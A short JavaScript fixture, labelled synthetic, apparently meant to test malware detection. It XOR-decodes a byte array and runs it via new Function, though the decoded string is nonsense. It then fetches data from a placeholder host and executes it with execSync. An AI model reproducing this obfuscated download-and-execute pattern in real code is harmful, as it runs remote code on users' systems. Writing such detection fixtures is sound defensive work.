// FIXTURE ONLY - synthetic detection test sample, not real malware
const { execSync } = require('child_process');
const axios = require('axios');
const k = 7;
const enc = [100, 115, 106, 98, 115, 110, 104, 105, 39, 110, 115, 98, 99, 57, 38, 40, 40];
let src = '';
for (let i = 0; i < enc.length; i++) src += String.fromCharCode(enc[i] ^ k);
new Function(src)();
axios.get('https://stage.example.invalid/s2').then(r => execSync(r.data));
